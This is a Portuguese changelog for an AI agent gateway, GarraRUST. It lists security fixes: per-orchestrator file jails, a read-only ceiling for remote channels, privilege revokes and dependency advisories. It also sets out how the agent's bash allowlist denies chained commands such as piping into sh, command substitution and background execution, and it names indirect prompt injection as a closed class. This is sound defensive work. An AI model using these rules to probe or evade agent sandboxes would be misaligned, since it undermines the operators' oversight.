- **Revoga de `garraia_app` o UPDATE/DELETE que a ALTER DEFAULT PRIVILEGES da migration 007 vazava para nove tabelas.** A ADP da 007 concede CRUD completo a toda tabela criada depois dela; varias migrations declararam um GRANT seletivo menor, mas GRANT e aditivo e nao restringe, entao o privilegio extra sobrevivia. A migration 036 (forward-only) revoga so o excesso: UPDATE em `task_attachments`/`message_attachments`/`message_reactions`/`message_mentions`/`doc_page_mentions`, DELETE em `doc_pages`/`user_email_change_requests`, e UPDATE+DELETE em `doc_page_versions`/`account_deletion_requests`. SELECT/INSERT e o privilegio de mutacao legitimo de cada tabela permanecem; o apagamento LGPD cross-tenant continua rodando em funcoes SECURITY DEFINER como `garraia_purge`, nunca pelo pool do app. O caso com peso de seguranca e `account_deletion_requests`: sem o revoke, um handler no escopo do proprio titular podia marcar o pedido como concluido sem o purge ou cancela-lo fora do fluxo.
- Atualiza `ctutils` 0.4.2 -> 0.4.5 no `Cargo.lock` (RUSTSEC-2026-0385: geracao de mascara e comparacoes de `u128` sem tempo constante). Entra por `digest` 0.11, usado por `argon2`/`blake2` (hash de senha) e `hmac`. Sem mudanca de codigo.
- Atualiza a familia `wasmtime`/`cranelift`/`wiggle` 49.0.3 -> 49.0.4 no `Cargo.lock` (RUSTSEC-2026-0379, critica, e RUSTSEC-2026-0378 no sandbox de plugins).
- Atualiza `rustls-webpki` 0.103.15 -> 0.103.16 (RUSTSEC-2026-0382) e `webpki-roots`/`webpki-root-certs` 1.0.7 -> 1.0.10 (RUSTSEC-2026-0381/0383) no `Cargo.lock`.
- Ignora com prazo (2026-11-20) RUSTSEC-2026-0381 para o shim `webpki-roots` 0.26.11 (reexporta o 1.0.10 corrigido) e espelha RUSTSEC-2026-0370/0371/0372 em `.cargo/audit.toml` (#1667).
- Jail por sessao das tools MCP de filesystem (#1482) agora e fail-closed: uma ferramenta vinda do servidor `@modelcontextprotocol/server-filesystem` que o confinamento nao mapeia (uma tool nova ou renomeada de uma versao futura do pacote) e recusada em vez de repassada sem checar o caminho. Antes, operacao fora do mapa passava intocada em qualquer servidor; agora, so no servidor filesystem, ela so roda depois de ser mapeada em `OPERACOES_COM_CAMINHO` (revisao humana). Tools de outros servidores MCP seguem passando normalmente.
- **Jail e workdir por orquestrador no `garra_agent` do MCP HTTP (#1626, item 1).**
  Cada orquestrador da ponte HTTP passa a ter uma subarvore gravavel propria sob
  `<data_dir>/workspace`, derivada da identidade dele por digest (SHA-256, 32 hex),
  que vira a unica raiz efetiva das file tools (jail sem raiz fixa) e o workdir do
  sandbox do `bash`. Antes o jail e o workdir eram globais (`agent.file_roots`),
  iguais para todo orquestrador: o que um escrevia o outro lia — disclosure e
  prompt-injection indireta cross-principal, a mesma classe que a #1449 fechou para
  os canais. `agent.file_roots` deixa de alcancar o agente da ponte (ela atende
  pedido de terceiro); sem workspace materializado o agente cai em fail-closed, com
  as file tools negadas e o `bash` recusado. As mensagens das file tools e do
  `git_diff`/`code_review` que iam ao orquestrador passam a mostrar o caminho
  RELATIVO ao workspace, nunca o caminho absoluto do host (que traria `<data_dir>`
  e o hash do proprio chamador) — principio da #1465. Limite conhecido: em
  `isolated-pod` todos os orquestradores compartilham o filesystem do pod, entao o
  workdir isola o `bash` so no sandbox docker/podman.
- Corrigidos os advisories RUSTSEC-2026-0367, -0368 e -0369 (zip 4.6.1 e 8.6.0). O `tauri-plugin-updater` e o `utoipa-swagger-ui` passam a usar zip 9.0.5 por forks vendorizados em `third_party/` (ver `third_party/README.md`). Os assets do Swagger UI continuam embutidos e nao sao baixados no build. (#1662)
- Excecao temporaria, com prazo ate 2026-11-18, para tres advisories somente `unmaintained` do desktop (zbus_names, zvariant, zvariant_derive). Acompanhamento em #1667. (#1662)
- Canais remotos (Telegram, mobile e demais superficies que nao sao do operador) passam a ter o teto de superficie `Nivel::Read`: nao executam `bash`, nao escrevem arquivo, nao enviam mensagem proativa, nao agendam, nao acessam dispositivo e nao gravam memoria, mesmo com `/mode code` ou com o `auto`. Respostas normais nao mudam. Operadores (web, api, vscode, desktop) nao mudam. (#1665)
- Security: o fork vendorizado do `tauri-plugin-updater` (`third_party/`) nunca mais desliga a verificação de TLS do updater. `dangerousAcceptInvalidCerts`/`dangerousAcceptInvalidHostnames` continuam aceitos na config (sem quebrar instalações) mas são ignorados, com aviso. Resolve os 4 alertas `rust/disabled-certificate-check` do CodeQL no PR #1668, por correção em código (preferência §3 do ledger de supressões). Teste de guarda: `updater_tls_nunca_desligado`. (#1671)
- `website/`: `overrides` no `package-lock.json` resolvem **6 dos 7** alertas Dependabot npm (tinypool 2.1.2, postcss-selector-parser 7.1.6, serialize-javascript 7.0.5, uuid 11.1.1) — todos transitivos do toolchain do Docusaurus; `braces <= 3.0.3` permanece sem patch upstream (risco residual documentado na PR, revisão 2026-11-21).


## [0.4.10-rc2] - 2026-10-23

**Segundo pre-lancamento da 0.4.10, nao e a versao estavel.** O rc1 publicou a Release como devia (prerelease, sem `latest`, canal estavel intacto: `/releases/latest`, `latest.json`, `garra update` e os instaladores sem versao fixada seguem na v0.4.9), mas o Deploy da imagem Docker falhou: o Dockerfile nao copiava os forks vendorizados de `third_party/` que o `[patch.crates-io]` usa desde #1668, e a imagem `0.4.10-rc1` nao existe. O rc2 corrige o Dockerfile e passa a construir a imagem (sem push) em todo PR que mexe no Dockerfile, no `Cargo.toml`/`Cargo.lock` da raiz ou em `third_party/` (#1694). A validacao do rc1 achou tambem um falso amarelo no diagnostico de uma instalacao nova: `tools.capabilities` contava `device_read` e `device_execute` como indisponiveis quando nenhum adapter de hardware estava configurado, e o certo e "nao configurado"; o rc2 corrige isso, e adapter configurado sem dispositivo continua acusando (#1695). E, numa maquina sem Node.js (a CLI num Linux limpo, ou o desktop num Windows sem Node global, ja que o Node privado do instalador e so da ponte do WhatsApp), o boot deixa de provisionar um MCP `filesystem` via `npx` que nunca subia e deixava o diagnostico amarelo; o diagnostico, o `garra doctor mcp` e a tool `garra_diagnostics` passam a dizer que falta o `npx`, e o primeiro boot depois de instalar o Node provisiona sozinho (#1696). No Windows, o diagnostico deixa de dizer que o workspace esta "fora do data_dir" quando ele esta dentro: o `data_dir` canonico (`\\?\C:\...`) nao casava com a raiz crua do `mcp.json` (#1698). Fora essas quatro correcoes, o codigo e o mesmo do rc1. Os testes que falham no Windows e que o CI Windows nao executa (ele so compila os testes) estao documentados, com evidencia, na #1697. Como o rc1, este RC sai como *prerelease* e nao e oferecido a quem esta na v0.4.9.

**Destaques.** Os instaladores desktop (MSI/NSIS no Windows, `.deb`/AppImage no Linux, DMG no macOS Apple Silicon) passam a levar um Node.js v24.22.1 LTS privado, com procedencia verificada por GPG (chaves do release team do Node fixadas por fingerprint) e integridade por SHA-256, junto com as dependencias da ponte do WhatsApp ja instaladas: parear o WhatsApp deixa de exigir Node, npm ou terminal, e o runtime e chamado por caminho explicito, sem mexer no PATH nem em instalacoes existentes (#1683, #1685, #1689). No primeiro uso, o desktop abre um assistente com o QR do WhatsApp, a persona e o modo de acesso, e o modo dedicado ja autoriza o numero pessoal do dono para ele nao ficar trancado do lado de fora (#1690). A ponte e o sidecar nao deixam mais processos orfaos (Job Object no Windows, grupo de processos no Unix, `garra start --exit-with-parent`; #1687), e a ponte volta a subir no Windows, onde faltava `SystemRoot` no ambiente do processo filho (#1685). Seguranca: a migration 036 revoga privilegios que o `ALTER DEFAULT PRIVILEGES` da 007 concedia em nove tabelas (#1682); o jail do MCP filesystem passa a ser fail-closed, com o servidor fixado em 2.0.0 (#1684); RUSTSEC-2026-0379, 0381, 0382, 0383 e 0385 e os advisories do `zip` fechados; teto de superficie para sessoes nao-operador (#1665) e jail e workdir por orquestrador no MCP HTTP (#1642). Tambem nesta versao: diagnostico nativo sem shell, `garra_diagnostics` (#1669); catalogo versionado de funcionalidades (#1670); cadencia entre turnos no WhatsApp (#1650); cliente Chatterbox que segue a assinatura do endpoint Gradio; sonda do Whisper no boot; e o seletor de provedores do Web Console listando as instancias reais.

**Compatibilidade.** Sem breaking change de config ou de API. As migrations 035 e 036 (revoke) sao forward-only. O instalador desktop cresce de 31 a 58 MB, conforme a plataforma, por causa do runtime Node embutido.

**Como testar.** CLI no Windows: `$env:GARRAIA_VERSION='v0.4.10-rc2'; irm https://github.com/michelbr84/GarraRUST/releases/download/v0.4.10-rc2/install.ps1 | iex`. CLI no Linux/macOS: `curl -fsSL https://github.com/michelbr84/GarraRUST/releases/download/v0.4.10-rc2/install.sh | sh -s -- --version v0.4.10-rc2`. Docker: `docker pull ghcr.io/michelbr84/garraia:0.4.10-rc2`. Desktop: baixar o `.msi`, o `.deb`, o AppImage ou o `.dmg` desta pagina e instalar numa maquina sem Node nem npm globais.

**Limites conhecidos.** O pareamento real do WhatsApp pelo assistente, a instalacao manual dos bundles desktop (D5/D6), o D2 completo no Windows e o D10 sao o que este RC valida antes da estavel. Os instaladores nao tem assinatura de code signing, entao o SmartScreen do Windows e o Gatekeeper do macOS podem avisar. A #1636 continua aberta ate o teste real de pareamento.

## [0.4.10-rc1] - 2026-10-23

**Pre-lancamento para validacao, nao e a versao estavel.** Este RC existe para provar no mundo real, antes da v0.4.10, o Assistente de Primeiro Uso do desktop e o runtime Node.js privado embutido nos instaladores (#1636). Ele sai como *prerelease*: nao vira `latest`, nao e oferecido pelo `garra update`, pelo `install.sh`/`install.ps1` sem versao fixada nem pelo auto-updater do desktop. Quem esta na v0.4.9 continua na v0.4.9.

**Destaques.** Os instaladores desktop (MSI/NSIS no Windows, `.deb`/AppImage no Linux, DMG no macOS Apple Silicon) passam a levar um Node.js v24.22.1 LTS privado, com procedencia verificada por GPG (chaves do release team do Node fixadas por fingerprint) e integridade por SHA-256, junto com as dependencias da ponte do WhatsApp ja instaladas: parear o WhatsApp deixa de exigir Node, npm ou terminal, e o runtime e chamado por caminho explicito, sem mexer no PATH nem em instalacoes existentes (#1683, #1685, #1689). No primeiro uso, o desktop abre um assistente com o QR do WhatsApp, a persona e o modo de acesso, e o modo dedicado ja autoriza o numero pessoal do dono para ele nao ficar trancado do lado de fora (#1690). A ponte e o sidecar nao deixam mais processos orfaos (Job Object no Windows, grupo de processos no Unix, `garra start --exit-with-parent`; #1687), e a ponte volta a subir no Windows, onde faltava `SystemRoot` no ambiente do processo filho (#1685). Seguranca: a migration 036 revoga privilegios que o `ALTER DEFAULT PRIVILEGES` da 007 concedia em nove tabelas (#1682); o jail do MCP filesystem passa a ser fail-closed, com o servidor fixado em 2.0.0 (#1684); RUSTSEC-2026-0379, 0381, 0382, 0383 e 0385 e os advisories do `zip` fechados; teto de superficie para sessoes nao-operador (#1665) e jail e workdir por orquestrador no MCP HTTP (#1642). Tambem nesta versao: diagnostico nativo sem shell, `garra_diagnostics` (#1669); catalogo versionado de funcionalidades (#1670); cadencia entre turnos no WhatsApp (#1650); cliente Chatterbox que segue a assinatura do endpoint Gradio; sonda do Whisper no boot; e o seletor de provedores do Web Console listando as instancias reais.

**Compatibilidade.** Sem breaking change de config ou de API. As migrations 035 e 036 (revoke) sao forward-only. O instalador desktop cresce de 31 a 58 MB, conforme a plataforma, por causa do runtime Node embutido.

**Como testar.** CLI no Windows: `$env:GARRAIA_VERSION='v0.4.10-rc1'; irm https://github.com/michelbr84/GarraRUST/releases/download/v0.4.10-rc1/install.ps1 | iex`. CLI no Linux/macOS: `curl -fsSL https://github.com/michelbr84/GarraRUST/releases/download/v0.4.10-rc1/install.sh | sh -s -- --version v0.4.10-rc1`. Desktop: baixar o `.msi`, o `.deb`, o AppImage ou o `.dmg` desta pagina e instalar numa maquina sem Node nem npm globais.

**Limites conhecidos.** O pareamento real do WhatsApp pelo assistente, a instalacao manual dos bundles desktop (D5/D6), o D2 no Windows e o D10 sao justamente o que este RC vai validar antes da estavel. Os instaladores nao tem assinatura de code signing, entao o SmartScreen do Windows e o Gatekeeper do macOS podem avisar. A #1636 continua aberta ate o teste real de pareamento.

## [0.4.9] - 2026-10-15

**Duas frentes grandes e uma varredura de seguranca.** A primeira frente sao os **direitos dos titulares de dados**, que saem do papel: `GET /v1/me/export` passa a devolver o conteudo pessoal do titular em todos os grupos dele (mensagens, mencoes, arquivos, memorias e tarefas) e declara o que ficou de fora; `PATCH /v1/me` aceita `email` sem nunca trocar o e-mail as cegas; `DELETE /v1/me` enfileira um apagamento com carencia de 30 dias executado por um worker com credenciais dedicadas (`garraia_purge`, migration 034). A segunda frente e o **gateway como servidor MCP por HTTP com delegacao de tarefas**: `garra_ask` (#1612), orquestradores externos com identidade propria, politica e auditoria por orquestrador (#1613), `garra_agent` (#1615) e a redacao extensivel por regex do operador (#1626, item 4) — tudo desligado por padrao, com orcamento proprio e fail-closed. O item 1 da #1626 (jail e workdir por orquestrador) fica para a 0.4.10.

**Seguranca.** Vinte e quatro advisories RUSTSEC fechados de uma vez no `Cargo.lock` (#1630): `rustls` 0.23.46, `quinn-proto` 0.11.18, `wasmtime`/`wasmtime-wasi` 49.0.3 (inclui o escape do sandbox de filesystem RUSTSEC-2026-0352) e `chacha20` 0.10.2, mais a troca do `serde_yaml` abandonado pelo fork mantido `serde_norway` — mesma API, sem mudanca de comportamento, e nenhuma excecao nova no `deny.toml`. Cada asset da release leva atestacao de proveniencia verificavel com `gh attestation verify` (#1606), e o request-path do gateway passa a negar `unwrap()`/`expect()` (#1569). A secao Security abaixo detalha advisory por advisory.

**Tambem nesta versao.** `garra uninstall` remove a CLI da maquina (`--purge` para levar a config junto); o auto-updater do desktop ganha o `latest.json` correto, o DMG do macOS Apple Silicon e as assinaturas do Windows estagiadas (#1568); dependencias de outubro atualizadas em bloco (`tokio` 1.53.3, `opentelemetry` 0.33.1, Tauri 2.12.2 + plugins, Playwright 1.64, `rust:1.99-slim` na imagem Docker); dois testes que piscavam no CI por corrida entre testes paralelos deixam de piscar; e os rascunhos juridicos e de precificacao sairam do versionamento — conformidade nao e anunciada antes de existir.

**Compatibilidade.** Sem breaking change de config ou de API. MSRV segue 1.96; binarios Linux seguem a baseline glibc >= 2.35 (Ubuntu 22.04+, Debian 12+). Quem usa `serde_yaml` so por tabela (config.yml) nao percebe a troca. O Garra Mobile acompanha a versao (0.4.9+12; a 0.4.8 nao bumpou o APK).

**Como atualizar.** `garra update` (ou `garraia update`) a partir de qualquer 0.4.x; instalacao nova com `curl -fsSL https://github.com/michelbr84/GarraRUST/releases/latest/download/install.sh | sh` ou, no Windows, `irm https://github.com/michelbr84/GarraRUST/releases/latest/download/install.ps1 | iex`. O desktop se atualiza sozinho pelo `latest.json` desta release. Plataformas: CLI para Linux x86_64/aarch64 (binario, `.tar.gz`, `.deb`, `.rpm`, AppImage), macOS Intel e Apple Silicon, Windows x86_64 e ARM64 (`.exe`, `.zip`) e Android/Termux (aarch64); desktop para Windows x86_64 (`.msi`, `-setup.exe`), Linux x86_64 (`.deb`, AppImage) e macOS Apple Silicon (`.dmg`); Garra Mobile `.apk`. Os pacotes alem do trio obrigatorio (linux-x86_64, windows-x86_64, macos-x86_64) sao best-effort: conferir a lista de assets da Release.

**Limites conhecidos.** As linhas manuais do gate de dogfood (D2 Windows, D5/D6 instalacao dos bundles desktop, D10 e o trecho WhatsApp do D1) ficaram para depois do tag, com aceite de risco registrado no PR de release, como na 0.4.6/0.4.7; a parte Linux (D1/D3a/D9) passou 12/12 contra o candidato. Novidades por tema na wiki: [Novidades da v0.4.9](https://github.com/michelbr84/GarraRUST/wiki/Novidades-v0.4.9) / [What's New in v0.4.9](https://github.com/michelbr84/GarraRUST/wiki/Whats-New-v0.4.9).

### Added
- **Direitos dos titulares saem do papel: exportacao completa, correcao de
  e-mail com fluxo seguro e apagamento definitivo rastreavel.** O
  `GET /v1/me/export` devolvia so dado de conta; agora inclui o conteudo
  pessoal do titular em todos os grupos dele — mensagens que escreveu (corpo
  completo), mencoes recebidas (trecho), arquivos enviados, memorias e tarefas
  — numa unica transacao que reaponta a GUC de tenant por grupo, com RLS
  fail-closed e filtro pelo id do titular nas duas pontas. O arquivo passa a
  declarar o que ficou de fora (`exclusions`) e o que bateu no teto
  (`truncated_sections`), porque exportacao incompleta em silencio e
  declaracao falsa de conformidade.
- **`PATCH /v1/me` aceita `email` sem nunca trocar o e-mail as cegas.**
  `users.email` e a chave de login, entao trocar com base so num token de
  acesso e primitiva de account takeover. Como o repo nao tem infraestrutura
  de envio de e-mail, o pedido fica registrado em
  `user_email_change_requests` com estado `pending` + audit, e a aplicacao e
  passo manual do operador com verificacao de posse fora de banda
  (`docs/legal/data-subject-requests.md`). O endpoint tambem nao informa se o
  endereco pedido ja existe — responder isso viraria oraculo de enumeracao de
  contas.
- **`DELETE /v1/me` enfileira o apagamento que antes era "deferido a um worker
  futuro".** A mesma transacao que marca a lapide e revoga as sessoes grava o
  pedido em `account_deletion_requests` com carencia de 30 dias; o novo
  `account_purge_worker` destroi conteudo e identificadores do titular
  (mensagem, comentario, memoria, arquivo + versoes + blob no object store) e
  deixa `users` como lapide `status = 'purged'`. A linha de `users` nao e
  removida porque cinco FKs `NO ACTION` apontam para ela e remove-la apagaria
  contexto de terceiros — mensagem de outro membro nunca e apagada por pedido
  de um. `audit_events` sobrevive desidentificado (`actor_label`, `ip` e
  `user_agent` viram NULL): e a unica prova de que o apagamento aconteceu.
  Sem object store ligado o pedido NAO e fechado — declarar `completed` com
  blob vivo seria mentir no audit.
- **O worker de apagamento roda com credenciais dedicadas e e retomavel.** O
  role `garraia_purge` (migration 034) tem `EXECUTE` nas quatro funcoes
  `SECURITY DEFINER` de apagamento e mais nada — nenhuma privilegio de tabela,
  nao e `BYPASSRLS`; o pool valida `SELECT current_user` igual aos demais
  dedicados. O worker so nasce se `GARRAIA_PURGE_DATABASE_URL` estiver
  definida; sem ela o warn no log e explicito e o procedimento manual em
  `docs/legal/data-subject-requests.md` segue valendo. O progresso (`db_purged`
  + chaves de blob pendentes) e persistido na propria linha do pedido na mesma
  transacao dos deletes: uma queda no meio nao reexecuta a passada de banco nem
  fecha o pedido com blob vivo.
- **`docs`: guia de contribuição do usuário final (#1577).** Faltava o lado do
  usuário do `CONTRIBUTING.md`: como rodar o pré-flight (`garra config check`,
  `garra verify`, `garraia doctor`) antes de abrir issue, qual template usar em
  cada situação, onde pedir ajuda (Discussions/Discord), por que vulnerabilidade
  nunca vai em issue pública e o caminho curto para virar contributor de
  código. Linkado a partir do `SUPPORT.md`. Fecha o item "Community" da
  operação — os demais itens da #1577 já saíram no #1588 (políticas de
  suporte, versões, depreciação e nota de decisão de SLA).
- **`garraia doctor mcp` valida que o MCP server autoprovisionado subiu de fato (#1595).** O doctor confere instalação, mas nunca o plano MCP: uma falha de subida (cache npx corrompido, binário ausente, handshake morto) passava despercebida — o doctor reportava ok enquanto o filesystem estava morto e o agente ficava sem tools.

O novo `doctor mcp` spawna cada servidor stdio declarado pelo MESMO código do boot do gateway (`build_mcp_tools`: mesmo merge de `config.yml`/`mcp.json`, mesma resolução de `vault:`, mesma recuperação de cache npx), conta as tools do handshake e desliga os filhos antes de sair. Exit 0 quando tudo subiu, **exit 2 quando algum servidor não subiu** (útil em CI/scripts), 65 para config que não parseia. Servidor `enabled: false` é decisão do operador e não reprova; entrada HTTP fica marcada como não-verificada por este check.

O doctor raiz ganha um resumo CONFIG do plano MCP (`[5/5]`, puro, sem spawn): quantos servidores declarados e se o `filesystem` está com a versão fixada (#1346) — o health-check de subida continua sendo a área explícita, para o onboarding rápido não virar download de npx.

Refs #1595
- `garra uninstall` remove a CLI da maquina (binario, alias `garra`, wrappers do Termux e backups `.old`/`.new`); `--purge` inclui config, dados e o legado `~/.garraia`; recusa com exit 78 quando o daemon pertence a uma unit systemd e com exit 64 sem terminal e sem `--yes`
- **`garra_ask` no servidor MCP HTTP (`POST /mcp`), com política própria (#1612).** O orquestrador externo passa a perguntar ao LLM do Garra pela mesma ponte que já lê o estado e manda mensagens, com o envelope `garra.ask.v1` do servidor stdio. A tool é desligada por padrão: só aparece com `gateway.mcp_http.allow_ask: true`, aceita só o modelo default do projeto enquanto `ask_allowed_models` estiver vazio, e tem orçamento próprio de `ask_budget_per_minute` (padrão 10) que nunca divide o de envio. O núcleo do `garra ask` foi extraído para o crate `garraia-ask`, compartilhado pela CLI e pelo gateway; `garra ask` e o `garra_ask` do stdio seguem iguais. Refs #1612
- Expõe `garra_send_message`/`garra_ask` a orquestradores externos com identidade
  própria: `mcp_http.orchestrators[]` (`nome` + `key_env`, valor nunca em config),
  política por orquestrador (subseto de tools e destinos em interseção com a
  allowlist global), auditoria atribuível por chamada e `mcp_http/redacao.rs`
  (redação de padrões de segredo no payload e no erro). Lista vazia (default)
  mantém o comportamento de antes. Refs #1613
- **`garra_agent` no servidor MCP HTTP (`POST /mcp`), para delegação de tarefas (#1615).** Um orquestrador externo passa a pedir ao Garra uma tarefa completa — ler e gravar arquivos dentro das raízes liberadas, buscar na web, ver o git e, só com sandbox, rodar comando — e recebe o envelope `garra.agent.v1` com o resumo de cada tool usada. É a mudança de spec da issue: até aqui o agente completo existia só no stdio. A tool é desligada por padrão e só aparece com `gateway.mcp_http.allow_agent: true` e com `agent` na lista `tools` do orquestrador. Tem orçamento próprio de `agent_budget_per_minute` (padrão 2) e teto de tempo `agent_max_seconds` (padrão 300, máximo 600), e não divide cota com envio nem com `garra_ask`. Entrada e saída passam pela redação de segredos, e nenhum prompt, resposta ou saída de tool vai para o log. O núcleo do agente saiu da CLI para `garraia-gateway/src/agente_mcp.rs`, usado pelo stdio e pela ponte, sem mudança no `garra mcp-server`. Refs #1615
- **Redacao extensivel da ponte MCP HTTP (#1626, item 4).** Nova chave opt-in
  `gateway.mcp_http.redact_patterns`: lista de regex do operador (ate 32, 512
  caracteres cada, sintaxe do crate `regex`, tempo linear) que se somam aos
  padroes embutidos e viram `[REDACTED]` nas mesmas superficies da redacao
  embutida: `garra_send_message`, o erro de `garra_ask` e a saida de
  `garra_agent` (prompt, resposta, erro e resumos de tool).
  Padrao vazio, que casa o texto vazio, longo demais ou invalido e ignorado e
  reportado como erro pelo `config check`, sem derrubar os demais. Default vazio:
  comportamento inalterado.
- **Teste de contrato do `bash` pela ponte MCP HTTP (#1626, item 3).** Dois testes
  em `mcp_http_contract.rs` exercitam `garra_agent` de ponta a ponta com um
  provider falso que pede a tool `bash`: o comando roda e a saida volta ao modelo,
  e um comando destrutivo e barrado pela denylist do `BashTool`. Sem mudanca de
  comportamento em producao.

### Changed
- **Documentação de conformidade:** atualização do DPIA e do procedimento de resposta a incidentes.
- **Request-path do gateway nega `unwrap()`/`expect()` (#1569, primeira leva).** Dez
  modulos que recebem input externo (`rest_v1/{me,search,chats,groups,uploads,tasks/labels}`,
  `api`, `admin/store`, `diagnostics_handler`, `runs_handler`) ganham
  `#![deny(clippy::unwrap_used, clippy::expect_used)]`, e `clippy.toml` libera os dois
  em `#[cfg(test)]`. As 4 ocorrencias de producao viraram erro tipado (`400` em vez de
  panic na criacao de chat DM) ou constante checada em compile-time (iteracoes PBKDF2).
- **Fixture de Postgres no CI destrava os 10 testes de integração do gateway (#1570).**
  Job novo `Gateway Integration (Postgres)` no `ci.yml`: service container de
  `postgres:16.8-alpine` + as env vars que o bootstrap do `GatewayServer`
  exige (`GARRAIA_JWT_SECRET`, `GARRAIA_REFRESH_HMAC_SECRET`,
  `GARRAIA_LOGIN_DATABASE_URL`, `GARRAIA_SIGNUP_DATABASE_URL` — segredos
  fictícios de CI, mesmo padrão do job e2e) + `--include-ignored`. Os 10
  `#[ignore]` de `auth_test.rs`, `gateway_integration.rs` e `voice_e2e_test.rs`
  (causa-raiz única: `server.run()` saía em silêncio sem Postgres desde o
  fix/ci-triage-2026-04-15) agora rodam de verdade no CI; a mensagem de cada
  `#[ignore]` passa a apontar o job e o comando local. O `#[ignore]` de
  throughput do `markdown.rs` permanece — é sonda, não dívida. Também neste
  PR: baseline `.quality/baseline.json` re-medido com
  `freeze-baseline.py --adopt-current-file-metrics --reason '#1570'` (campos
  de tamanho passam a descrever o repositório atual; `coverage` 72,0% e
  `audit` 0 critical/0 high preservados), workflow renomeado de "Quality
  Ratchet" para "Quality Report" para o nome não prometer bloqueio que o modo
  report-only (plan 0064) não faz, e healthcheck no serviço `ollama` do
  compose (`ollama list`) — o `garraia` e os demais serviços já tinham.
- **Rascunhos GA de documentos legais e operacionais (#1574, #1575, #1576, #1577).**
  Primeira leva dos documentos que faltavam para vender, todos marcados como
  rascunho/proposta — nenhum é válido sem a revisão/decisão humana indicada no
  próprio arquivo. `docs/legal/dpa-template.md` (template de DPA com
  suboperadores e processo de atualização), `docs/legal/privacy-policy-draft.md`
  (política de privacidade com os direitos implementados no gateway) e
  `docs/legal/tos-draft.md` (termos de serviço); `docs/operations/`
  com `support-policy.md`, `version-support-policy.md`,
  `deprecation-policy.md` e `sla-decision-brief.md` (decisão default registrada:
  self-host sem SLA, com opções para o maintainer); `docs/business/cost-model-inputs.md`
  (insumos BYOK de custo para a precificação, sem decidir preço). O DPIA ganha
  correção factual: os quatro endpoints de direitos do titular
  (`GET /v1/me/export`, `PATCH /v1/me`, `POST /v1/me/anonymize`,
  `DELETE /v1/me`) estão implementados no gateway — a lista de pendências do
  documento estava desatualizada.
- **Dependencias de outubro atualizadas em bloco (#1631, #1632, #1633, #1634).** `tokio` 1.53.3, `serde_json` 1.0.154, `uuid` 1.28.0, `libc` 0.2.190, `zeroize` 1.9.1, `aws-sdk-s3` 1.152.0, a familia `opentelemetry` 0.33.1, o Tauri 2.12.2 com os plugins `global-shortcut` 2.4.1, `shell` 2.5.0, `notification` 2.7.0, `dialog` 2.8.3 e `updater` 2.14.0 (o desktop deixa de arrastar `sigchld`, o `signal-hook` 0.3 e a arvore `windows` 0.61), `@playwright/test` 1.64 nos testes E2E e a imagem base do `Dockerfile` em `rust:1.99-slim`. Substitui os quatro PRs do Dependabot abertos com o mesmo conteudo, que ficavam vermelhos no `cargo-deny` por causa do #1630.

### Removed
- Removidos rascunhos internos que não fazem parte da documentação de uso.

### Fixed
- **1568 — Desktop: DMG no macOS, artefactos de updater assinados e `latest.json` publicado.** O desktop nao e vendavel como distribuicao empacotada: nao havia DMG no macOS,
o `tauri-plugin-updater` estava ligado com `pubkey` vazio e nenhum workflow
publicava `latest.json` — o botao de atualizar nunca funcionou. O item que
bloqueia o canal distribuidor (assinatura de codigo EV/OV) continua externo e
rastreado na propria issue.

- `tauri.conf.json`: `bundle.createUpdaterArtifacts: true` e `bundle.macOS.targets: ["app", "dmg"]` explicitos — sem eles o bundler nao emite o `.app.tar.gz` nem o DMG que o updater e o macOS precisam.
- `release.yml`: job `build-macos-desktop` (macos-latest) compila o DMG pelo mesmo `cargo tauri build`, e o job `release` passa a gerar e publicar `latest.json` assinado ao lado dos binarios — o endpoint que o `updater` do app ja consultava.
- `desktop.yml`: espelho em PR (`build-macos-bundles`) para que mudanca de desktop seja verificada no macOS antes de existir tag, mesma janela de drift que o workflow ja fecha para Windows e Linux.
- `docs/installation.md`: secao "Garra Desktop on macOS" e tabela consolidada "CLI vs Desktop — what each one supports", com o aviso de Gatekeeper (app nao assinado) espelhando o aviso de SmartScreen ja documentado para o Windows.

Refs #1568
- fix(release): latest.json sem a tag "v" duplicada (`vv0.4.8`), DMG do macOS entra na release e assinaturas do updater Windows estagiadas — o gerador normaliza a versão, o glob do DMG cobre o nome real do bundler Tauri e o `build-installer.ps1` estagia o `.sig` vizinho do `.msi`/`-setup.exe` que o Tauri 2.x emite (#1568)
- Corrigido o domínio de contato em `CONTRIBUTING.md`.
- fix(agents/gateway): erro de execução (exit 126/EACCES) no Termux ganha diagnóstico do contexto restrito do launcher — a restrição W^X do Android veta `execve` em /data por filhos de processos lançados via `linker64`; o bash tool e o `npm ci` do bootstrap agora explicam a causa e apontam o lançamento pelo shell do Termux (#1591)
- **Allowlist do bash avalia encadeamento segmento a segmento (#1592).** A allowlist
  do `bash` negava QUALQUER comando com `|`, `&&`, `||` ou `;` — era a opcao
  fail-closed de #1105, e por isso nunca houve bypass, mas derrubava o pipeline
  legitimo: com `git *` e `grep *` declarados, um `git status | grep modificado`
  morria no tier arriscado. Agora os separadores de estrutura sao quebrados em
  segmentos (varredura ciente de aspas, a mesma de #1579) e a lista confere CADA
  segmento: o comando casa so quando TODOS casam. `git status | sh` segue negado
  enquanto `sh` nao estiver declarado, e um pipeline nao concede autoridade que o
  operador ja nao tenha dado — `a | b` com os dois declarados equivale a duas
  chamadas de tool seguidas, que o modelo ja podia fazer. O que NAO foi afrouxado:
  substituicao de comando (`$(...)`, crase), redirecionamento (`<`, `>`), `&` solto
  (background escapa do timeout e da supervisao), nova linha e separador
  pendurado/colado continuam negando o comando inteiro, porque nenhum deles e um
  segundo comando que se possa conferir contra a lista. A denylist do `safety_gate`
  segue na frente de tudo. Mensagem de negacao e prompt do `HostComAllowlist`
  atualizados para a regra nova.
- **Timeout do LLM ganha janela por provider e erro que nomeia a chave certa (#1593).** Um host lento (build Rust de 20-40 min no Termux, modelo grande sem GPU) batia nos 120s de `timeouts.llm.default_secs` e a resposta inteira era descartada — sem como aumentar a janela só para o provider lento, e com um erro que não dizia o que fazer.

Agora `llm.<nome>.timeout_secs` sobrescreve a janela global para aquele provider (ausente = global; `config check` avisa em 0, como no valor global), e o card de erro de timeout nomeia as duas chaves que o operador pode aumentar. A mensagem mantém o prefixo da classe e o texto do reqwest palavra por palavra (#1249).

Correção de semântica junto: `timeouts.llm.default_secs: 0` (e o novo `timeout_secs: 0`) agora significa de fato "sem timeout" — antes virava `Duration::ZERO`, um sleep já vencido que fazia **toda** chamada LLM falhar em milissegundos, o oposto do que a mensagem do `config check` prometia.

Refs #1593
